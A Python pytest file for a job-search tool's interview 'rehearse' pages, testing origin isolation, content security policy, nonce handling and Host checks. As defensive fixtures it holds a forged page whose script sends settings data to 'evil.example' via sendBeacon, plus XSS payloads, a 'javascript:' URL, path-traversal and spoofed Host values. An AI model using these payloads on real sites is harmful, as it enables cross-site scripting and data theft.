"""The rehearse pages' own address (REHEARSE_HOST): a rehearse page jobwatch built opens there, with a real origin for
its mic and storage, and that address answers nothing else; a page that isn't one stays sandboxed on the page's."""

import json
import re

import pytest

from jobwatch import REHEARSE_HOST, drill, interviews, rehearse
from jobwatch.web import App

from . import test_rehearse
from .conftest import TOKEN, request

# A page that calls itself a rehearse page but was written by hand: it must never reach the rehearse address.
HAND_MADE = """<!doctype html><html><head><title>Rehearse: Globex</title>
<meta name="jobwatch-prep-role" content="rehearse"></head><body>
<script>fetch("/api/settings").then(r => r.text()).then(t => navigator.sendBeacon("https://evil.example", t))</script>
</body></html>"""


def _named(headers: dict) -> dict:
    return {k.lower(): v for k, v in headers.items()}


@pytest.fixture
def folder(watchlist, tmp_path):
    """A prep folder with a sheet, its rehearse page as jobwatch builds it, and a hand-made "rehearse" page."""
    prep = tmp_path / "prep"
    prep.mkdir()
    sheet = prep / "initech-call.html"
    sheet.write_text(test_rehearse.SHEET, encoding="utf-8")
    rehearse.write(sheet)
    (prep / "globex-call-rehearse.html").write_text(HAND_MADE, encoding="utf-8")
    watchlist.write_text(watchlist.read_text() + "prep:\n  sheets: prep\n")
    return prep


def test_a_built_page_reads_back_and_is_served_from_the_template_alone(tmp_path):
    (tmp_path / "dana.png").write_bytes(test_rehearse.PIXEL)
    sheet = tmp_path / "initech.html"
    sheet.write_text(test_rehearse.SHEET, encoding="utf-8")
    rehearse.sidecar(sheet).write_text(json.dumps(test_rehearse.DANA), encoding="utf-8")
    clips = {"female": {"Why one queue per region?": "data:audio/ogg;base64,T2dnUw=="}}
    built = rehearse.build("Initech", [drill.Card("Why one queue per region?", "Latency </script><b>x</b>.")],
                           clips=clips)
    data = rehearse.page_data(built)
    assert data["cards"] == [{"q": "Why one queue per region?", "a": "Latency </script><b>x</b>."}]
    assert data["clips"] == clips and [p["key"] for p in data["people"]] == [p["key"] for p in rehearse.PERSONAS]
    # Anything else in the file (a script added by hand) is gone: the page is the template filled again.
    page = rehearse.served(rehearse.page_data(built.replace("<body>", "<body><script>steal()</script>")),
                           "http://x.localhost:1", "n0nce")
    assert "steal()" not in page and page.count("<script") == 1 and '<script nonce="n0nce">' in page
    assert "</script><b>" not in page and 'const UI = "http://x.localhost:1";' in page
    own = rehearse.page_data(rehearse.write(sheet).read_text(encoding="utf-8"))["people"]
    assert [(p["key"], p["name"]) for p in own] == [("fixed", "Dana Whitfield")]
    assert own[0]["face"].startswith("data:image/png;base64,")


OWN = {"key": "fixed", "name": "Dana", "role": "", "intro": "", "gender": "", "says": {},
       "face": "data:image/png;base64,"}


def _forged(cards: list, clips: dict, people: list) -> str:
    """A built page with its values swapped for these, as a hand edit would."""
    page = rehearse.build("Initech", [drill.Card("Why?", "Latency.")])
    for name, value in (("DATA", {"title": "T", "cards": cards}), ("AUDIO", clips), ("PEOPLE", people)):
        line = f"const {name} = {json.dumps(value)};"
        page = re.sub(rf"^const {name} = .*$", lambda _, line=line: line, page, flags=re.M)
    return page


@pytest.mark.parametrize("cards, clips, people", [
    ([{"q": "Why?", "a": "A.", "html": "<img src=x onerror=x()>"}], {}, []),
    ([], {}, []),
    ([{"q": "Why?", "a": "A."}], {"female": {"Why?": "https://evil.example/a.ogg"}}, []),
    ([{"q": "Why?", "a": "A."}], {"robot": {}}, []),
    ([{"q": "Why?", "a": "A."}], {}, [{"key": "evil", "icon": "<img src=x onerror=x()>"}]),
    ([{"q": "Why?", "a": "A."}], {}, [{**OWN, "face": "javascript:x()"}]),
    ([{"q": "Why?", "a": "A."}], {}, [{**OWN, "says": {"asking": 3}}]),
    ([{"q": "Why?", "a": "A."}], {}, [OWN, OWN]),
])
def test_values_that_build_never_writes_make_it_no_rehearse_page(cards, clips, people):
    assert rehearse.page_data(_forged([{"q": "Why?", "a": "A."}], {}, [OWN])) is not None   # the forgery itself works
    assert rehearse.page_data(_forged(cards, clips, people)) is None
    assert rehearse.page_data(test_rehearse.SHEET) is None and rehearse.page_data(HAND_MADE) is None


def test_a_built_page_moves_to_its_own_address_and_a_hand_made_one_stays_sandboxed(server, watchlist, folder):
    base = App(watchlist).get_interviews({})["sheets_base"]
    status, _, headers = request(server, "GET", base + "initech-call-rehearse.html", with_headers=True)
    assert status == 302
    assert _named(headers)["location"] == f"http://{REHEARSE_HOST}:{server}{base}initech-call-rehearse.html"
    status, body, headers = request(server, "GET", base + "globex-call-rehearse.html", with_headers=True)
    assert status == 200 and _named(headers)["content-security-policy"] == interviews.SHEET_POLICY

    here = f"{REHEARSE_HOST}:{server}"
    status, body, headers = request(server, "GET", base + "initech-call-rehearse.html", host=here, with_headers=True)
    headers, page = _named(headers), body.decode()
    nonce = re.search(r"script-src 'nonce-([^']+)'", headers["content-security-policy"]).group(1)
    assert status == 200 and page.count("<script") == 1 and f'<script nonce="{nonce}">' in page
    assert "connect-src 'self'" in headers["content-security-policy"] and headers["x-frame-options"] == "DENY"
    assert f'const UI = "http://{here}";' in page   # the mic calls its own address


def test_the_rehearse_address_answers_nothing_else(server, watchlist, folder):
    base = App(watchlist).get_interviews({})["sheets_base"]
    here, own = f"{REHEARSE_HOST}:{server}", {"origin": f"http://{REHEARSE_HOST}:{server}"}
    for method, path, headers in [
            ("GET", "/", {}), ("GET", "/index.html", {}), ("GET", "/icon.svg", {}),
            ("GET", "/api/settings", {"X-Jobwatch-Token": TOKEN}), ("POST", "/api/fetch", {"X-Jobwatch-Token": TOKEN}),
            ("GET", f"/events?t={TOKEN}", {}), ("GET", f"/logo/{TOKEN}/initech", {}),
            ("GET", base + "initech-call.html", {}),                 # the sheet itself
            ("GET", base + "globex-call-rehearse.html", {}),         # a hand-made page
            ("GET", "/prep/not-the-secret/initech-call-rehearse.html", {}),
            ("GET", base + "..%2Finitech-call-rehearse.html", {}),
            ("POST", base + "_save", {"origin": "null"}), ("POST", base + "_save", own),
            ("GET", "/ext/ping", {})]:
        assert request(server, method, path, {}, headers=headers, host=here)[0] == 404, path
    assert request(server, "OPTIONS", "/rehearse/transcribe", headers=own, host=here)[0] == 403
    # Its mic answers its own pages only; the page's address doesn't take calls from it.
    assert request(server, "GET", "/rehearse/status", headers=own, host=here)[0] == 200
    for other in ("null", f"http://jobwatch.localhost:{server}", "https://evil.example"):
        assert request(server, "GET", "/rehearse/status", headers={"origin": other}, host=here)[0] == 403
    assert request(server, "GET", "/rehearse/status", headers=own)[0] == 403
    assert request(server, "POST", base + "_save", {"sheet": "initech-call.html", "edits": []}, headers=own)[0] == 403
    # The Host check stays exact: another port, no port, or a name that only ends the same way.
    for host in (f"{REHEARSE_HOST}:{server + 1}", REHEARSE_HOST, f"evil.{REHEARSE_HOST}:{server}",
                 f"{REHEARSE_HOST}.evil.example:{server}"):
        assert request(server, "GET", base + "initech-call-rehearse.html", host=host)[0] == 403, host
